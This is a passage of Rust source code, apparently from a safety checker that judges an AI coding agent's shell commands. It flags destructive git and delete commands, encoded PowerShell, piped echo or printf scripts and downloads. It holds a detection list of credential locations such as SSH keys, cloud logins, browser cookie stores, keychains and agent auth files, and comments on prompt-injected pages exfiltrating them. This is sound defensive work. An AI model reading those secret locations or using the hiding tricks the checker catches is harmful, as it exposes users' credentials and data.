            "ex",
            "ep",
            "exec",
            "windowstyle",
            "w",
            "workingdirectory",
            "wd",
            "outputformat",
            "of",
            "inputformat",
            "if",
            "configurationname",
            "settingsfile",
            "custompipename",
            "psconsolefile",
            "version",
        ];
        let ps = self.deeper(Shell::PowerShell);
        let run = |rest: &[Word]| {
            if rest.iter().any(|w| w.dynamic) {
                return true;
            }
            let text = rest
                .iter()
                .map(|w| w.text.as_str())
                .collect::<Vec<_>>()
                .join(" ");
            match text.as_str() {
                "" | "-" => input.runs(|i| ps.script(i)),
                t => ps.script(t),
            }
        };
        let mut first = None;
        let mut i = 0;
        while let Some(w) = args.get(i) {
            let t = w.text.to_ascii_lowercase();
            let Some(o) = t.strip_prefix('-').or_else(|| t.strip_prefix('/')) else {
                first.get_or_insert(i);
                i += 1;
                continue;
            };
            if o.is_empty() {
                return run(&[]);
            }
            if "command".starts_with(o) {
                return run(&args[i + 1..]);
            }
            if o == "ec" || (o.starts_with('e') && "encodedcommand".starts_with(o)) {
                return true;
            }
            if "file".starts_with(o) {
                return false;
            }
            i += if first.is_none() && TAKES_VALUE.contains(&o) {
                2
            } else {
                1
            };
        }
        run(&args[first.unwrap_or(args.len())..])
    }

    /// Whether a `git` command (its arguments) is in the set ([`destroys`]).
    fn git(self, a: &[Word]) -> bool {
        let mut i = 0;
        while let Some(w) = a.get(i) {
            match w.text.as_str() {
                // A config value can be a command git runs (`core.pager`, `core.editor`, `alias.x=!..`).
                "-c" => {
                    if let Some(v) = a.get(i + 1) {
                        let value = v.text.split_once('=').map_or("", |(_, v)| v);
                        if v.dynamic
                            || self
                                .deeper(Shell::Posix)
                                .script(value.trim_start_matches('!'))
                        {
                            return true;
                        }
                    }
                    i += 2;
                }
                "-C" | "--git-dir" | "--work-tree" | "--namespace" | "--super-prefix"
                | "--config-env" => i += 2,
                t if t.starts_with('-') => i += 1,
                _ => break,
            }
        }
        let Some(sub) = a.get(i) else {
            return false;
        };
        if sub.dynamic {
            return true;
        }
        let rest: Vec<&str> = a[i + 1..].iter().map(|w| w.text.as_str()).collect();
        let has = |o: &str| rest.contains(&o);
        // A cluster of short options (`-fd`) with one of `letters` in it.
        let short = |letters: &str| {
            rest.iter().any(|x| {
                x.len() > 1
                    && x.starts_with('-')
                    && !x.starts_with("--")
                    && x[1..].chars().any(|c| letters.contains(c))
            })
        };
        match sub.text.as_str() {
            "push" | "clean" | "prune" | "filter-branch" | "filter-repo" => true,
            "reset" => has("--hard"),
            "checkout" => checkout_discards(&rest),
            "restore" => !(has("--staged") || short("S")) || has("--worktree") || short("W"),
            "switch" => {
                has("--discard-changes") || has("--force") || has("--force-create") || short("fC")
            }
            "branch" => has("--delete") || has("--force") || short("dDfMC"),
            "tag" => has("--delete") || has("--force") || short("df"),
            "stash" => matches!(rest.first(), Some(&("drop" | "clear"))),
            "rm" => !has("--cached"),
            "reflog" => matches!(rest.first(), Some(&("expire" | "delete"))),
            "gc" => rest.iter().any(|x| x.starts_with("--prune")),
            "update-ref" => has("-d"),
            "worktree" => rest.first() == Some(&"remove"),
            _ => false,
        }
    }
}

/// Whether a `git checkout` (its arguments after `checkout`) throws away changes in the work tree: paths after `--`, a
/// pathspec `.`, `-f`, `-p`, `--ours`, `--theirs`, `-m`, `-B` (resets a branch), a path list from a file, or more than one
/// name (a commit and the paths it restores). One name alone is taken as a branch.
fn checkout_discards(a: &[&str]) -> bool {
    let mut names = 0;
    let mut i = 0;
    while let Some(&x) = a.get(i) {
        match x {
            "--" => return i + 1 < a.len(),
            "-f" | "--force" | "-p" | "--patch" | "--ours" | "--theirs" | "-m" | "--merge"
            | "-B" | "." | ":/" => return true,
            x if x.starts_with("--pathspec-from-file") => return true,
            "-b" | "--orphan" => i += 1,
            x if x.starts_with('-') => {}
            _ => names += 1,
        }
        i += 1;
    }
    names > 1
}

/// The words a command starts at, past what only introduces it: POSIX reserved words (`if`, `then`, `do`, `!`, ..) and
/// assignments (`FOO=1 rm x`); PowerShell's keywords, assignments (`$x = rm y`) and call operators (`&`, `.`), and
/// whether one was there (a value after it runs).
fn command_start(words: &[Word], ps: bool) -> (&[Word], bool) {
    const POSIX_LEAD: &[&str] = &[
        "!", "if", "then", "elif", "else", "while", "until", "do", "done", "fi", "esac",
    ];
    const PS_LEAD: &[&str] = &[
        "if", "elseif", "else", "while", "until", "do", "try", "catch", "finally", "return",
        "throw", "exit", "begin", "process", "end",
    ];
    const PS_ASSIGN: &[&str] = &["=", "+=", "-=", "*=", "/=", "%=", "??="];
    let mut w = words;
    let mut called = false;
    while let Some((first, rest)) = w.split_first() {
        if ps
            && first.dynamic
            && rest
                .first()
                .is_some_and(|n| PS_ASSIGN.contains(&n.text.as_str()))
        {
            w = &rest[1..];
            continue;
        }
        let plain = !first.quoted && !first.dynamic;
        let t = first.text.to_ascii_lowercase();
        let call = ps && plain && matches!(t.as_str(), "&" | ".");
        let lead = plain && if ps { PS_LEAD } else { POSIX_LEAD }.contains(&t.as_str());
        if !(call || lead || (!ps && assigns(first))) {
            break;
        }
        called |= call;
        w = rest;
    }
    (w, called)
}

/// Whether a POSIX word is an assignment (`NAME=value`, `NAME+=value`, `a[1]=x`) rather than a command's name.
fn assigns(w: &Word) -> bool {
    let Some((name, _)) = w.text.split_once('=') else {
        return false;
    };
    let name = name.strip_suffix('+').unwrap_or(name);
    let name = name.split('[').next().unwrap_or_default();
    name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
        && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// The name a command runs by, as [`destroys`] compares it: its file name without the folder, lower case (Windows finds
/// `RM.exe` for `rm`) and without `.exe`, `.cmd` or `.bat`. `None` when it is only known when the command runs (`$RM`,
/// `$(which rm)`), unless a folder separator follows the last expansion (`$HOME/bin/rm` runs `rm`).
fn run_name(w: &Word) -> Option<String> {
    let known = w.text.get(if w.dynamic { w.dyn_at } else { 0 }..)?;
    if w.dynamic && !known.contains(['/', '\\']) {
        return None;
    }
    let base = known.rsplit(['/', '\\']).next()?.to_ascii_lowercase();
    Some(
        [".exe", ".cmd", ".bat"]
            .iter()
            .find_map(|x| base.strip_suffix(x))
            .map(String::from)
            .unwrap_or(base),
    )
}

/// What a command reads on its input, for a shell (or `iex`) that runs it.
#[derive(Debug, Clone, PartialEq)]
enum Fed {
    Nothing,
    /// A script it may be: the text, once per way the producer's shell may decode it ([`printed`]).
    Text(Vec<String>),
    /// Not known here (a variable, a substitution, a file, text that is not sure): what runs is known only when it runs.
    Unknown,
}

impl Fed {
    /// Whether `f` holds of a script the input may be, or the input is not known.
    fn runs(&self, f: impl Fn(&str) -> bool) -> bool {
        match self {
            Fed::Nothing => false,
            Fed::Text(t) => t.iter().any(|t| f(t)),
            Fed::Unknown => true,
        }
    }

    /// Every text it may be, for a SQL client.
    fn joined(&self) -> String {
        match self {
            Fed::Text(t) => t.join(" "),
            _ => String::new(),
        }
    }
}

/// What the command `parts[n]` reads on its input: a here-document's lines or a here-string, a file it is redirected
/// from (not known here), or what the command before it prints through a pipe ([`printed`]).
fn fed(parts: &[Part], n: usize, shell: Shell) -> Fed {
    let p = &parts[n];
    if let Some(t) = &p.input {
        return if p.input_unknown {
            Fed::Unknown
        } else {
            Fed::Text(vec![t.clone()])
        };
    }
    if !p.reads.is_empty() {
        return Fed::Unknown;
    }
    match n.checked_sub(1) {
        Some(before) if p.piped => printed(parts, before, shell),
        _ => Fed::Nothing,
    }
}

/// What the command `parts[n]` prints when that is known here, for a shell (or `iex`) reading it through a pipe: `echo`'s
/// and `printf`'s output as their shells decode it (`printf '\x72m' | sh` runs `rm`; [`printf_texts`], [`echo_texts`]),
/// what `cat` passes on, PowerShell's `Write-Output` and a quoted string. Unknown when a variable, a substitution or a
/// file decides it, and for a group. Nothing for any other command: `curl .. | sh` runs what is not in the command.
fn printed(parts: &[Part], n: usize, shell: Shell) -> Fed {
    let ps = shell == Shell::PowerShell;
    let (words, _) = command_start(&parts[n].words, ps);
    let Some((first, args)) = words.split_first() else {
        return Fed::Unknown;
    };
    let text = |ws: &[Word]| {
        ws.iter()
            .map(|w| w.text.as_str())
            .collect::<Vec<_>>()
            .join(" ")
            .replace("\\n", "\n")
    };
    if ps && first.quoted {
        return if words.iter().any(|w| w.dynamic) {
            Fed::Unknown
        } else {
            Fed::Text(vec![text(words)])
        };
    }
    if ps && first.dynamic {
        return Fed::Unknown;
    }
    if !ps && !first.quoted && matches!(first.text.as_str(), "{" | "}") {
        return Fed::Unknown;
    }
    let Some(name) = run_name(first) else {
        return Fed::Nothing;
    };
    let dynamic = args.iter().any(|w| w.dynamic);
    match name.as_str() {
        "echo" | "printf" | "write-output" | "write" if dynamic => Fed::Unknown,
        "echo" if ps => Fed::Text(vec![text(echo_args(args).1)]),
        "write-output" | "write" if ps => Fed::Text(vec![text(args)]),
        "echo" => echo_texts(args).map_or(Fed::Unknown, Fed::Text),
        "printf" => printf_texts(args).map_or(Fed::Unknown, Fed::Text),
        "cat" | "gc" | "type" | "get-content" if ps || name == "cat" => {
            // A file named (`-` is the input) is not known here.
            if args
                .iter()
                .any(|w| w.dynamic || !(w.text.starts_with('-') || w.text.is_empty()))
            {
                Fed::Unknown
            } else {
                fed(parts, n, shell)
            }
        }
        _ => Fed::Nothing,
    }
}

/// `echo`'s options (`-n`, `-e`, `-E`, in any cluster), and its arguments after them.
fn echo_args(args: &[Word]) -> (&[Word], &[Word]) {
    let flags = args
        .iter()
        .take_while(|w| {
            w.text.len() > 1
                && w.text.starts_with('-')
                && w.text[1..].chars().all(|c| "neE".contains(c))
        })
        .count();
    args.split_at(flags)
}

/// What POSIX `echo` prints, in each way a shell may print it: as written; and, unless `-E` was given last, with
/// backslash escapes decoded as bash's `echo -e` does (`\xHH`, `\0NNN`, `\uHHHH`) and as dash and zsh do without it. `None`
/// when a decoded text is not sure ([`escape_run`]).
fn echo_texts(args: &[Word]) -> Option<Vec<String>> {
    let (flags, rest) = echo_args(args);
    let text = rest
        .iter()
        .map(|w| w.text.as_str())
        .collect::<Vec<_>>()
        .join(" ");
    let last = flags
        .iter()
        .flat_map(|w| w.text.chars())
        .rfind(|c| matches!(c, 'e' | 'E'));
    let mut out = vec![text.clone()];
    if last != Some('E') {
        for zero in [false, true] {
            let (decoded, sure) = decode_escapes(&text, zero);
            sure.then_some(())?;
            if !out.contains(&decoded) {
                out.push(decoded);
            }
        }
    }
    Some(out)
}

/// What POSIX `printf` prints: its format with escapes decoded and each conversion given its argument (`%s` as written,
/// `%b` with its escapes decoded, any other as written), the format used again while arguments remain; one text per way
/// `%b` reads an octal escape ([`escape_run`]). `None` when it is not known here (a width taken from an argument, a
/// conversion it does not know, a text that is not sure).
fn printf_texts(args: &[Word]) -> Option<Vec<String>> {
    let args = match args.first().map(|w| w.text.as_str()) {
        Some("--") => &args[1..],
        _ => args,
    };
    let (format, rest) = args.split_first()?;
    if format.text.starts_with('-') && format.text.len() > 1 {
        // `-v var` sets a variable and prints nothing.
        return (format.text == "-v").then(Vec::new);
    }
    let mut out = vec![];
    for zero in [false, true] {
        let text = printf_render(&format.text, rest, zero)?;
        if !out.contains(&text) {
            out.push(text);
        }
    }
    Some(out)
}

/// One pass over `printf`'s format, as often as its arguments need ([`printf_texts`]).
fn printf_render(format: &str, rest: &[Word], zero: bool) -> Option<String> {
    let f: Vec<char> = format.chars().collect();
    let mut out = String::new();
    let mut used = 0;
    // The literal run before a conversion, its escapes decoded.
    let flush = |lit: &mut String, out: &mut String| -> Option<()> {
        let (t, sure) = decode_escapes(lit, false);
        sure.then_some(())?;
        out.push_str(&t);
        lit.clear();
        Some(())
    };
    loop {
        let before = used;
        let mut i = 0;
        let mut lit = String::new();
        while let Some(&ch) = f.get(i) {
            i += 1;
            match ch {
                '\\' => {
                    lit.push('\\');
                    if let Some(&n) = f.get(i) {
                        lit.push(n);
                        i += 1;
                    }
                }
                '%' if f.get(i) == Some(&'%') => {
                    i += 1;
                    lit.push('%');
                }
                '%' => {
                    flush(&mut lit, &mut out)?;
                    while f.get(i).is_some_and(|c| "-+ #0'".contains(*c)) {
                        i += 1;
                    }
                    while f.get(i).is_some_and(char::is_ascii_digit) {
                        i += 1;
                    }
                    if f.get(i) == Some(&'.') {
                        i += 1;
                        while f.get(i).is_some_and(char::is_ascii_digit) {
                            i += 1;
                        }
                    }
                    let conv = *f.get(i)?;
                    i += 1;
                    let arg = rest.get(used).map(|w| w.text.as_str()).unwrap_or_default();
                    used += 1;
                    match conv {
                        'b' => {
                            let (t, sure) = decode_escapes(arg, zero);
                            sure.then_some(())?;
                            out.push_str(&t);
                        }
                        's' | 'q' | 'Q' | 'd' | 'i' | 'u' | 'o' | 'x' | 'X' | 'e' | 'E' | 'f'
                        | 'F' | 'g' | 'G' | 'a' | 'A' => out.push_str(arg),
                        'c' => out.extend(arg.chars().next()),
                        _ => return None,
                    }
                }
                c => lit.push(c),
            }
        }
        flush(&mut lit, &mut out)?;
        if used == before || used >= rest.len() {
            return Some(out);
        }
    }
}

/// The delete check for a script [`commands`] cannot read (an unclosed quote or group, a `case` pattern's `)`): every
/// word in it, as written and with its ANSI-C quoting decoded ([`decode_ansi_c`]), is taken as a possible command name,
/// so a name in the set anywhere stops, and so does `git` with any of the subcommands [`Judge::git`] can find
/// destructive.
fn unread_destroys(cmd: &str) -> bool {
    const GIT: &[&str] = &[
        "push",
        "clean",
        "reset",
        "checkout",
        "restore",
        "switch",
        "branch",
        "tag",
        "stash",
        "rm",
        "reflog",
        "gc",
        "prune",
        "filter-branch",
        "filter-repo",
        "update-ref",
        "worktree",
    ];
    let decoded = cmd.contains("$'").then(|| decode_ansi_c(cmd));
    let words: Vec<String> = std::iter::once(cmd)
        .chain(decoded.as_deref())
        .flat_map(|t| t.split(|c: char| c.is_whitespace() || ";&|()`{}<>\"'$,=!".contains(c)))
        .filter(|w| !w.is_empty())
        .filter_map(|w| {
            run_name(&Word {
                text: w.to_string(),
                ..Word::default()
            })
        })
        .collect();
    let any = |set: &[&str]| words.iter().any(|w| set.contains(&w.as_str()));
    any(DELETES)
        || any(PS_DELETES)
        || any(SENDS)
        || any(&["-delete", "publish", "unpublish"])
        || words.iter().any(|w| w.starts_with("mkfs"))
        || (any(&["git"]) && any(GIT))
}

/// Whether a PowerShell script downloads, by cmdlet or alias, any case, in any of its commands, so Auto asks about it.
/// (Its deletes are in the set Skip stops for, [`destroys`].)
fn powershell_downloads(cmd: &str) -> bool {
    const DOWNLOADS: &[&str] = &[
        "invoke-webrequest",
        "iwr",
        "invoke-restmethod",
        "irm",
        "curl",
        "wget",
        "start-bitstransfer",
    ];
    shell_parts(cmd, Shell::PowerShell).is_some_and(|parts| {
        parts
            .iter()
            .filter_map(|p| p.words.first())
            .any(|w| DOWNLOADS.contains(&command_name(w, Shell::PowerShell).as_str()))
    })
}

/// The name a command is looked up by: as written for a POSIX shell; for PowerShell, which looks names up in any case,
/// lower case and without `.exe`.
fn command_name(w: &Word, shell: Shell) -> String {
    match shell {
        Shell::Posix => w.text.clone(),
        Shell::PowerShell => {
            let n = w.text.to_ascii_lowercase();
            n.strip_suffix(".exe").map(String::from).unwrap_or(n)
        }
    }
}

/// Whether a path a command names stays in the run's folder. A relative path does when it never climbs (`..`): the
/// command runs where the agent's shell is, the run's folder or a folder in it. An absolute path does only when `root`
/// is known and the path resolves under it ([`resolve_in`]), or under the run's scratch folder ([`inside_scratch`]). A home
/// path (`~`) and a drive-relative one (`C:x`) never do.
fn path_inside(p: &str, place: Place) -> bool {
    let b = p.as_bytes();
    let drive = b.len() >= 2 && b[1] == b':' && b[0].is_ascii_alphabetic();
    if p.starts_with('~') || (drive && !matches!(b.get(2), Some(b'/' | b'\\'))) {
        return false;
    }
    if !(drive || p.starts_with('/') || p.starts_with('\\')) {
        return !p.split(['/', '\\']).any(|part| part == "..");
    }
    if let Some(root) = place.root.and_then(|r| std::fs::canonicalize(r).ok()) {
        if resolve_in(&root, p).is_some_and(|full| full.starts_with(&root)) {
            return true;
        }
    }
    inside_scratch(p, place.scratch)
}

/// Whether a file a shell command writes (a redirection's target, `tee`'s files, `Set-Content -Path`) lands in the run's
/// folder or its scratch folder, as the file system resolves it from `at` (the folder the command's shell is in, canonical)
/// through links and junctions ([`resolve_in`]), and outside every `.git` in them. Never a device (`/dev/..`, `/proc/..`,
/// `NUL`, `COM1.txt`), a name with a `:` past a drive letter (an NTFS stream, a PowerShell provider such as `Env:x`), a
/// wildcard, a home or drive-relative path (`~/x`, `C:x`), or a relative path that climbs (`..`). On Windows a path rooted
/// without a drive (`/tmp/x`, `\x`) is not either: Git Bash maps it somewhere else. No run folder known: never.
fn writes_inside(p: &str, at: &std::path::Path, place: Place) -> bool {
    let b = p.as_bytes();
    let drive = b.len() >= 2 && b[1] == b':' && b[0].is_ascii_alphabetic();
    let rooted = p.starts_with(['/', '\\']);
    // PowerShell reads `\` as a separator on every system.
    let names = || p.split(['/', '\\']);
    if p.is_empty()
        || p.starts_with('~')
        || p.contains(['*', '?', '[', ']'])
        || p.char_indices()
            .any(|(i, c)| c == ':' && !(drive && i == 1))
        || (drive && !matches!(b.get(2), Some(b'/' | b'\\')))
        || (!drive && !rooted && names().any(|x| x == ".."))
        || (cfg!(windows) && rooted)
        || ["/dev/", "/proc/", "/sys/"]
            .iter()
            .any(|d| p.starts_with(d))
        || names().any(|n| device_name(n) || git_name(n))
    {
        return false;
    }
    let canon = |d: Option<&std::path::Path>| d.and_then(|d| std::fs::canonicalize(d).ok());
    let (Some(root), Some(full)) = (canon(place.root), resolve_in(at, p)) else {
        return false;
    };
    [Some(root), canon(place.scratch)]
        .into_iter()
        .flatten()
        .any(|dir| {
            full.strip_prefix(&dir).is_ok_and(|rest| {
                rest.components().next().is_some()
                    && !rest
                        .components()
                        .any(|c| git_name(&c.as_os_str().to_string_lossy()))
            })
        })
}

/// Whether one name on a path is `.git` as the file system reads it: in any case, with the trailing dots and spaces
/// Windows drops (`.git.` is `.git`), and before a `:` (`.git::$INDEX_ALLOCATION` is the folder itself on NTFS). Writing
/// there changes what git runs: a hook, `core.fsmonitor`, an alias, `core.hooksPath`.
fn git_name(n: &str) -> bool {
    let n = n.split(':').next().unwrap_or_default();
    n.trim_end_matches(['.', ' ']).eq_ignore_ascii_case(".git")
}

/// Whether one name on a path is `.codex`, read as [`git_name`] reads `.git`. Codex loads a project's config and its
/// exec-policy rules from there (the person's from `~/.codex`): a rule written there runs a command unasked from Codex's
/// next start, past every rule the hub holds.
fn codex_name(n: &str) -> bool {
    let n = n.split(':').next().unwrap_or_default();
    n.trim_end_matches(['.', ' '])
        .eq_ignore_ascii_case(".codex")
}

/// A Windows device name (`CON`, `NUL`, `COM1`, `LPT1`, with any extension): writing to it writes to the device, in any
/// folder.
fn device_name(part: &str) -> bool {
    let stem = part
        .split('.')
        .next()
        .unwrap_or_default()
        .trim_end_matches(' ')
        .to_ascii_uppercase();
    let numbered = |rest: &str| {
        let mut c = rest.chars();
        c.next()
            .is_some_and(|d| d.is_ascii_digit() || "\u{b9}\u{b2}\u{b3}".contains(d))
            && c.next().is_none()
    };
    matches!(
        stem.as_str(),
        "CON" | "PRN" | "AUX" | "NUL" | "CONIN$" | "CONOUT$"
    ) || (["COM", "LPT"].iter().any(|d| stem.starts_with(d)) && numbered(&stem[3..]))
}

/// What a credential location is: a folder, everything in which is a secret (`.ssh`, a cloud CLI's login folder, a
/// browser profile), or one file (an `.npmrc` with a registry token, an agent CLI's login).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Keep {
    Folder,
    File,
}

/// Where people keep secrets, by the names on the path (lower case, `/` between names), found anywhere on the path a read
/// names and on the path it resolves to ([`secret_target`]). Any `.env` file is one too ([`env_file`]). Small and explicit
/// on purpose: a floor against a read whose result an injected page then has sent somewhere, not a boundary (that needs an
/// OS sandbox). Tested name by name (`every_credential_location_asks_outside_the_folder_and_is_its_own_inside`).
const SECRETS: &[(&str, Keep)] = &[
    // Keys and cloud logins.
    (".ssh", Keep::Folder),
    (".gnupg", Keep::Folder),
    (".aws", Keep::Folder),
    (".azure", Keep::Folder),
    (".config/gcloud", Keep::Folder),
    // Windows: `%APPDATA%\gcloud`.
    ("roaming/gcloud", Keep::Folder),
    (".kube", Keep::Folder),
    (".docker/config.json", Keep::File),
    // Tokens for git, GitHub and package registries.
    (".netrc", Keep::File),
    ("_netrc", Keep::File),
    (".git-credentials", Keep::File),
    (".config/gh", Keep::Folder),
    // Windows: `%APPDATA%\GitHub CLI`.
    ("github cli", Keep::Folder),
    (".npmrc", Keep::File),
    (".pypirc", Keep::File),
    // The agent CLIs' own logins.
    (".claude/.credentials.json", Keep::File),
    (".codex/auth.json", Keep::File),
    (".gemini/oauth_creds.json", Keep::File),
    // Browser profiles: saved passwords, cookies, card data and the key that opens them (Chrome, Edge and Brave keep
    // their profiles in `User Data` on Windows).
    ("user data", Keep::Folder),
    ("login data", Keep::File),
    ("login data for account", Keep::File),
    ("cookies", Keep::File),
    ("web data", Keep::File),
    ("local state", Keep::File),
    ("firefox/profiles", Keep::Folder),
    (".mozilla/firefox", Keep::Folder),
    // The OS credential stores: Windows Credential Manager and its DPAPI keys, the macOS keychains, the Linux keyrings.
    ("microsoft/credentials", Keep::Folder),
    ("microsoft/vault", Keep::Folder),
    ("microsoft/protect", Keep::Folder),
    ("library/keychains", Keep::Folder),
    (".local/share/keyrings", Keep::Folder),
    // Sequence's own: the app's profile (its store, with every project's memory, and its web view), each account's CLI
    // login home, a debug profile's file vault (`seq_vault::profile::DIR`), seqd's store.
    ("app.sequence.next", Keep::Folder),
    (".sequence/accounts", Keep::Folder),
    ("test-only-vault", Keep::Folder),
    (".sequence/sequence.db", Keep::File),
];

/// A `.env` file (`.env`, `.env.local`, `.env.production`), not a template kept in the repo (`.env.example`,
/// `.env.sample`, `.env.template`).
fn env_file(name: &str) -> bool {
    name == ".env"
        || name.strip_prefix(".env.").is_some_and(|rest| {
            !rest.is_empty() && !matches!(rest, "example" | "sample" | "template")
        })
}

/// `p` without the verbatim or device prefix (`\\?\`, `\\.\`) a Windows path may be written with.
fn unverbatim(p: &str) -> &str {
    [r"\\?\", r"\\.\", "//?/", "//./"]
        .iter()
        .find_map(|x| p.strip_prefix(x))
        .unwrap_or(p)
}

/// The names of a path as the file system compares them: lower case, without what Windows drops (trailing dots and
/// spaces) or reads as a stream or a provider after a `:` (past the first name, which may be a drive), `.` and `..`
/// resolved by name (a leading `..` is kept). Also whether it starts at a root (`/x`, `C:\x`).
fn path_names(p: &str) -> (Vec<String>, bool) {
    let p = unverbatim(p);
    let b = p.as_bytes();
    let rooted =
        p.starts_with(['/', '\\']) || (b.len() >= 2 && b[1] == b':' && b[0].is_ascii_alphabetic());
    let mut out: Vec<String> = vec![];
    for (i, part) in p.split(['/', '\\']).enumerate() {
        let part = if i == 0 {
            part
        } else {
            part.split(':').next().unwrap_or_default()
        };
        match part {
            "" | "." => {}
            ".." if out
                .last()
                .is_some_and(|l| l != ".." && !l.starts_with('~') && !l.ends_with(':')) =>
            {
                out.pop();
            }
            ".." => out.push(part.into()),
            _ => {
                let n = part.trim_end_matches(['.', ' ']).to_lowercase();
                if !n.is_empty() {
                    out.push(n);
                }
            }
        }
    }
    (out, rooted)
}

/// Whether a path name has a wildcard (`*`, `?`, `[..]`).
fn wild(n: &str) -> bool {
    n.contains(['*', '?', '['])
}

/// Whether the wildcard pattern `g` matches the name `n` (both lower case): `*` any run of characters, `?` one, `[..]` one
/// of a set (`!` or `^` first negates it, `a-z` is a range). Without `dots` (a POSIX shell's own wildcards) a name that
/// starts with `.` is matched only by a pattern that starts with one.
fn glob_match(g: &str, n: &str, dots: bool) -> bool {
    fn go(g: &[char], n: &[char]) -> bool {
        match g.split_first() {
            None => n.is_empty(),
            Some(('*', rest)) => (0..=n.len()).any(|k| go(rest, &n[k..])),
            Some(('?', rest)) => !n.is_empty() && go(rest, &n[1..]),
            Some(('[', rest)) => {
                // A `]` first in the set is in it.
                let close = rest.iter().skip(1).position(|&c| c == ']').map(|i| i + 1);
                match (close, n.split_first()) {
                    (Some(close), Some((&c, after))) => {
                        let (neg, set) = match rest[..close].split_first() {
                            Some(('!' | '^', set)) => (true, set),
                            _ => (false, &rest[..close]),
                        };
                        let (mut hit, mut i) = (false, 0);
                        while i < set.len() {
                            if i + 2 < set.len() && set[i + 1] == '-' {
                                hit |= set[i] <= c && c <= set[i + 2];
                                i += 3;
                            } else {
                                hit |= set[i] == c;
                                i += 1;
                            }
                        }
                        hit != neg && go(&rest[close + 1..], after)
                    }
                    // An unclosed `[` is itself.
                    (None, Some((&c, after))) => c == '[' && go(rest, after),
                    _ => false,
                }
            }
            Some((&c, rest)) => n.first() == Some(&c) && go(rest, &n[1..]),
        }
    }
    if !dots && n.starts_with('.') && !g.starts_with('.') {
        return false;
    }
    let (g, n): (Vec<char>, Vec<char>) = (g.chars().collect(), n.chars().collect());
    go(&g, &n)
}

/// One name of a secret location as [`reaches`] lays it out: a name from [`SECRETS`], any `.env` file, or any names at
/// all (the folders above it; for a folder, what is in it).
#[derive(Debug, Clone, Copy)]
enum Slot {
    Name(&'static str),
    Env,
    Any,
}

/// How a read is judged ([`secret_target`]). `files`: it reads what is in the files (`cat`, the Read tool), where a
/// wildcard or a search can reach a secret; otherwise it reads only names (`ls`, the Glob tool) and only a secret it names
/// counts. `broad`: where it starts holds secrets wholesale ([`broad`]). `dots`: its wildcards match a name that starts
/// with `.` (PowerShell's and the agent tools' do; a POSIX shell's do not).
#[derive(Debug, Clone, Copy)]
struct How {
    files: bool,
    broad: bool,
    dots: bool,
}

/// Whether the name `g` of a path a read names (maybe a wildcard) can be the name `slot` of a secret location. A
/// wildcard alone (`*`) names nothing: it reaches a secret only in a read of files, where secrets are (a broad folder, a
/// secret location's own names: `mid`), or as a dot file it matches in any folder (`.env`). A literal name also matches a
/// database's journal (`Cookies-journal`).
fn matches_slot(g: &str, slot: Slot, how: How, mid: bool) -> bool {
    let one = |n: &str| {
        if !wild(g) {
            return g == n
                || ["-journal", "-wal", "-shm"]
                    .iter()
                    .any(|x| g.strip_suffix(x) == Some(n));
        }
        let alone = g.chars().all(|c| matches!(c, '*' | '?'));
        if alone && !(how.files && (how.broad || mid || (how.dots && n.starts_with('.')))) {
            return false;
        }
        glob_match(g, n, how.dots)
    };
    match slot {
        Slot::Name(n) => one(n),
        Slot::Env if !wild(g) => env_file(g),
        Slot::Env => [
            ".env",
            ".env.local",
            ".env.production",
            ".env.development",
            ".env.test",
        ]
        .iter()
        .any(|n| one(n)),
        Slot::Any => true,
    }
}

/// Whether the names `t` (a path, maybe with wildcards; `**` is any names) can be a path laid out as `x`: one secret
/// location with [`Slot::Any`] around it. A `**` makes up a secret location's names only in a read of files that starts
/// somewhere broad, or that is already in a secret location's names (`~/.config/**` reaches `gcloud`).
fn reaches(t: &[String], x: &[Slot], how: How) -> bool {
    let (m, n) = (t.len(), x.len());
    let mut dp = vec![vec![false; n + 1]; m + 1];
    dp[m][n] = true;
    for i in (0..=m).rev() {
        for j in (0..=n).rev() {
            if i == m && j == n {
                continue;
            }
            let star = t.get(i).is_some_and(|g| g == "**");
            let mut v = star && dp[i + 1][j];
            if let Some(&slot) = x.get(j) {
                let mid = j > 0 && !matches!(x[j - 1], Slot::Any);
                v |= match slot {
                    Slot::Any => dp[i][j + 1] || (i < m && dp[i + 1][j]),
                    _ if i == m => false,
                    _ if star => how.files && (how.broad || mid) && dp[i][j + 1],
                    _ => matches_slot(&t[i], slot, how, mid) && dp[i + 1][j + 1],
                };
            }
            dp[i][j] = v;
        }
    }
    dp[0][0]
}

/// Whether the names `t` can reach a secret location ([`SECRETS`], a `.env` file).
fn names_secret(t: &[String], how: How) -> bool {
    reaches(t, &[Slot::Any, Slot::Env], how)
        || SECRETS.iter().any(|(p, keep)| {
            let mut x = vec![Slot::Any];
            x.extend(p.split('/').map(Slot::Name));
            if *keep == Keep::Folder {
                x.push(Slot::Any);
            }
            reaches(t, &x, how)
        })
}

/// Whether the path `p` (as the file system names it, no wildcards) is, or is inside, a place people keep secrets
/// ([`SECRETS`], a `.env` file): what another of the person's computers may never list or read
/// (`crate::envapi`).
pub fn secret_path(p: &std::path::Path) -> bool {
    let how = How {
        files: true,
        broad: false,
        dots: false,
    };
    names_secret(&path_names(&p.to_string_lossy()).0, how)
}

/// This person's home folder as the process knows it (`HOME`, `USERPROFILE`), canonical.
fn homes() -> &'static [std::path::PathBuf] {
    static HOMES: std::sync::OnceLock<Vec<std::path::PathBuf>> = std::sync::OnceLock::new();
    HOMES.get_or_init(|| {
        ["HOME", "USERPROFILE"]
            .iter()
            .filter_map(std::env::var_os)
            .filter_map(|h| std::fs::canonicalize(h).ok())
            .collect()
    })
}

/// Whether a folder (its names) is a home folder: `~` (or `~user`), one in a folder of homes (`C:\Users\<name>`,
/// `/home/<name>`, `/Users/<name>`), or `/root`.
fn home_names(names: &[String], rooted: bool) -> bool {
    let up = names.len().checked_sub(2).map(|i| names[i].as_str());
    (names.len() == 1 && names[0].starts_with('~'))
        || matches!(up, Some("users" | "home"))
        || (rooted && names == ["root"])
}

/// Whether the canonical folder `p` is a home folder ([`home_names`], or this person's own).
fn home_folder(p: &std::path::Path) -> bool {
    home_names(&path_names(&p.to_string_lossy()).0, true) || homes().iter().any(|h| h == p)
}

/// Whether a search or a wildcard starting in a folder (its names) can reach secrets wholesale: a home folder, a folder of
/// homes or a root above them (`C:\Users`, `/home`, `/`, a drive), or Windows' `AppData` folders. (A folder that holds a
/// secret location by its names, `~/.config` for `gcloud`, is followed in [`reaches`].)
fn broad(names: &[String], rooted: bool) -> bool {
    let last = names.last().map(String::as_str);
    let up = names.len().checked_sub(2).map(|i| names[i].as_str());
